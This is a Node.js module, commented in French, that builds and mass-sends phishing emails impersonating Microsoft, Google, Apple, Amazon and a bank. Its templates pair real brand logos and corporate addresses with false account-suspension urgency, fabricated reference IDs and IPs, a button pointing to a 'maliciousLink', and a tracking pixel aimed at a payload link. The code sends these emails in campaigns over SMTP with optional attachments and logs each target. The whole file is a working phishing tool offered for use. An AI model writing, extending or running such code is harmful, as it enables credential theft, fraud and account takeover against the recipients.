const nodemailer = require('nodemailer');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

class EmailSender {
  constructor(outputDir = './output/email') {
    this.outputDir = outputDir;
    this.campaignsDir = path.join(outputDir, 'campaigns');
    if (!fs.existsSync(this.campaignsDir)) fs.mkdirSync(this.campaignsDir, { recursive: true });
    this.smtpPool = new Map();
  }

  generateCampaignId() {
    return 'eml_' + crypto.randomBytes(4).toString('hex') + '_' + Date.now();
  }

  // Crée un transport SMTP réutilisable
  createTransport(config) {
    const key = config.host + ':' + config.port + ':' + config.auth.user;
    if (this.smtpPool.has(key)) return this.smtpPool.get(key);
    const transporter = nodemailer.createTransport(config);
    this.smtpPool.set(key, transporter);
    return transporter;
  }

  // Génère un email de phishing avec lien malveillant
  async generatePhishingEmail(opts = {}) {
    const {
      targetEmail,
      template = 'microsoft',
      subject = 'Vérification de sécurité requise',
      fromName = 'Service Sécurité',
      fromEmail = 'security@example.com',
      maliciousLink,
      payloadLink,
      urgency = true
    } = opts;

    const templates = {
      microsoft: {
        logo: 'https://logincdn.msauth.net/shared/1.0/content/images/microsoft_logo_ee5c8d9fb6248c938fd0dc19370e90bd.svg',
        color: '#0078d4',
        title: 'Microsoft Account',
        body: `Nous avons détecté une activité inhabituelle sur votre compte Microsoft. Pour protéger vos informations, veuillez vérifier votre identité immédiatement.`,
        cta: 'Vérifier mon compte',
        footer: 'Microsoft Corporation | One Microsoft Way, Redmond, WA 98052'
      },
      google: {
        logo: 'https://www.google.com/images/branding/googlelogo/2x/googlelogo_color_92x30dp.png',
        color: '#1a73e8',
        title: 'Google',
        body: `Une tentative de connexion suspecte a été bloquée sur votre compte Google. Confirmez que c'était vous pour éviter la suspension de votre compte.`,
        cta: 'C\'était moi',
        footer: 'Google LLC, 1600 Amphitheatre Parkway, Mountain View, CA 94043'
      },
      apple: {
        logo: 'https://www.apple.com/ac/globalnav/7/fr_FR/images/be15095f-5a20-57d0-ad14-cf4c638e223e/apple_image_large.svg',
        color: '#000000',
        title: 'Apple ID',
        body: `Votre Apple ID a été verrouillé pour des raisons de sécurité. Veuillez confirmer vos informations pour restaurer l'accès.`,
        cta: 'Déverrouiller',
        footer: 'Apple Inc. | One Apple Park Way, Cupertino, CA 95014'
      },
      amazon: {
        logo: 'https://upload.wikimedia.org/wikipedia/commons/a/a9/Amazon_logo.svg',
        color: '#ff9900',
        title: 'Amazon',
        body: `Nous avons remarqué une activité inhabituelle sur votre compte Amazon. Veuillez vérifier vos informations de paiement pour éviter toute interruption de service.`,
        cta: 'Vérifier mes informations',
        footer: 'Amazon.com, Inc. | 410 Terry Ave N, Seattle, WA 98109'
      },
      bank: {
        logo: '',
        color: '#cc0000',
        title: 'Service Bancaire',
        body: `Alerte sécurité : un virement suspect a été détecté sur votre compte. Veuillez vous connecter immédiatement pour l'annuler.`,
        cta: 'Voir les détails',
        footer: 'Service Client Bancaire'
      }
    };

    const t = templates[template] || templates.microsoft;
    const urgencyBanner = urgency ? `<div style="background:${t.color};color:#fff;padding:12px;text-align:center;font-size:13px;font-weight:600;">ACTION REQUISE - Votre compte sera suspendu dans 24h</div>` : '';

    const html = `<!DOCTYPE html>
<html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>${subject}</title></head>
<body style="margin:0;padding:0;background:#f5f5f5;font-family:Arial,sans-serif;">
${urgencyBanner}
<table width="100%" cellpadding="0" cellspacing="0" border="0"><tr><td align="center" style="padding:40px 20px;">
<table width="600" cellpadding="0" cellspacing="0" border="0" style="background:#fff;border-radius:8px;box-shadow:0 2px 8px rgba(0,0,0,0.1);">
<tr><td style="padding:40px 40px 20px;text-align:center;">
${t.logo ? `<img src="${t.logo}" width="120" style="margin-bottom:20px;" alt="${t.title}">` : `<h1 style="color:${t.color};font-size:24px;margin:0;">${t.title}</h1>`}
<h2 style="color:#333;font-size:18px;font-weight:400;margin:20px 0 10px;">${subject}</h2>
</td></tr>
<tr><td style="padding:0 40px 20px;color:#555;font-size:14px;line-height:1.6;">
<p>${t.body}</p>
<p style="background:#fff3cd;border:1px solid #ffc107;border-radius:4px;padding:12px;color:#856404;font-size:13px;">
<strong>Reference ID:</strong> ${crypto.randomBytes(8).toString('hex').toUpperCase()}<br>
<strong>Date:</strong> ${new Date().toLocaleString('fr-FR')}<br>
<strong>IP:</strong> ${this._randomIP()}
</p>
</td></tr>
<tr><td style="padding:0 40px 30px;text-align:center;">
<a href="${maliciousLink}" style="display:inline-block;background:${t.color};color:#fff;text-decoration:none;padding:14px 40px;border-radius:4px;font-size:14px;font-weight:600;">${t.cta}</a>
</td></tr>
<tr><td style="padding:0 40px 20px;color:#777;font-size:12px;line-height:1.5;">
<p>Si vous ne reconnaissez pas cette activité, veuillez ignorer cet email. Pour plus d'informations, consultez notre centre d'aide.</p>
<p style="border-top:1px solid #eee;padding-top:15px;margin-top:15px;color:#999;font-size:11px;">
${t.footer}<br>Cet email a été envoyé à ${targetEmail || "l'utilisateur"}
</p>
</td></tr>
</table>
</td></tr></table>
<img src="${payloadLink || maliciousLink}?track=open&id=${crypto.randomBytes(8).toString('hex')}" width="1" height="1" style="display:block;">
</body></html>`;

    const text = `${t.title} - ${subject}\n\n${t.body}\n\nVeuillez vérifier votre compte : ${maliciousLink}\n\n${t.footer}`;

    const campId = this.generateCampaignId();
    const campPath = path.join(this.campaignsDir, campId);
    fs.mkdirSync(campPath, { recursive: true });
    fs.writeFileSync(path.join(campPath, 'email.html'), html);
    fs.writeFileSync(path.join(campPath, 'email.txt'), text);
    fs.writeFileSync(path.join(campPath, 'meta.json'), JSON.stringify({ campId, template, targetEmail, maliciousLink, payloadLink, created: new Date().toISOString() }, null, 2));

    return { campId, html, text, path: campPath, subject, fromName, fromEmail };
  }

  // Envoie un email via SMTP
  async sendEmail(smtpConfig, opts) {
    const transporter = this.createTransport(smtpConfig);
    const { to, subject, html, text, attachments = [] } = opts;
    
    const info = await transporter.sendMail({
      from: `"${opts.fromName || 'OMNI'}" <${opts.fromEmail || smtpConfig.auth.user}>`,
      to,
      subject,
      text,
      html,
      attachments: attachments.map(a => ({
        filename: a.filename,
        content: a.content || fs.readFileSync(a.path),
        contentType: a.contentType
      }))
    });

    return { messageId: info.messageId, accepted: info.accepted, rejected: info.rejected };
  }

  // Envoie une campagne complète
  async sendCampaign(smtpConfig, campaign) {
    const results = [];
    const targets = Array.isArray(campaign.targets) ? campaign.targets : [campaign.targets];
    
    for (const target of targets) {
      try {
        const email = await this.generatePhishingEmail({
          targetEmail: target,
          template: campaign.template,
          subject: campaign.subject,
          fromName: campaign.fromName,
          fromEmail: campaign.fromEmail,
          maliciousLink: campaign.maliciousLink,
          payloadLink: campaign.payloadLink,
          urgency: campaign.urgency
        });
        
        const res = await this.sendEmail(smtpConfig, {
          to: target,
          subject: email.subject,
          html: email.html,
          text: email.text,
          fromName: email.fromName,
          fromEmail: email.fromEmail,
          attachments: campaign.attachments || []
        });
        
        results.push({ target, status: 'sent', messageId: res.messageId });
      } catch (e) {
        results.push({ target, status: 'failed', error: e.message });
      }
    }
    
    return { results, total: targets.length, sent: results.filter(r => r.status === 'sent').length };
  }

  // Génère un tracker pixel (1x1 transparent)
  generateTrackerPixel(callbackURL, campaignId) {
    return `${callbackURL}/track?c=${campaignId}&e={{email}}&t=${Date.now()}`;
  }

  // Génère un lien de tracking
  generateTrackingLink(originalURL, campaignId, email) {
    const encoded = Buffer.from(originalURL).toString('base64');
    return `http://localhost:8080/redirect?c=${campaignId}&e=${encodeURIComponent(email)}&u=${encoded}`;
  }

  _randomIP() {
    return `${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}`;
  }

  listCampaigns() {
    return fs.readdirSync(this.campaignsDir)
      .filter(d => d.startsWith('eml_'))
      .map(id => {
        const metaPath = path.join(this.campaignsDir, id, 'meta.json');
        if (fs.existsSync(metaPath)) {
          return JSON.parse(fs.readFileSync(metaPath, 'utf8'));
        }
        return { id };
      });
  }
}

module.exports = EmailSender;


